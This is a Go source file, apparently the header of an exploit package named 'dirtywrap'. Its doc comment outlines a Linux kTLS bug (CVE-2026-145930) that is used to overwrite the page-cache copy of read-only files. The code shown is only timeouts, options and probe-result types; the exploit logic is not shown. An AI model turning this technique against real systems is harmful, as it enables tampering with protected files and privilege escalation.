// Package dirtywrap implements a page-cache write primitive using
// CVE-2026-145930 ("Dirty Wrap"), a copy-cursor bug in the Linux kTLS
// send path.
//
// The primitive opens a target file read-only, splices its page-cache pages
// into a kernel TLS record held open with MSG_MORE, and lets a stale copy
// cursor write attacker-controlled bytes into those spliced pages. Nothing is
// written to disk and drop_caches restores the original file contents.
package dirtywrap

import "time"

const (
	// DefaultTimeout is how long Write waits for a pass to make progress
	// before giving up. The race route on pre-6.5 kernels can occasionally
	// lose many races in a row, so this is generous; the timeout only bounds
	// periods of no progress on a patched kernel.
	DefaultTimeout = 30 * time.Second

	// ProbeTimeout keeps preflight bounded when DirtyWrap is not exploitable.
	ProbeTimeout = 5 * time.Second
)

// Options controls a DirtyWrap write.
type Options struct {
	// Timeout bounds how long the primitive retries when a pass makes no
	// progress. Zero uses DefaultTimeout.
	Timeout time.Duration

	// ForceRace skips the deterministic splice_to_socket route and uses the
	// race route on kernels older than 6.5. Useful for testing the fallback.
	ForceRace bool
}

// ProbeInfo reports which route proved the primitive and how long probing took.
type ProbeInfo struct {
	Route    string
	Duration time.Duration
}
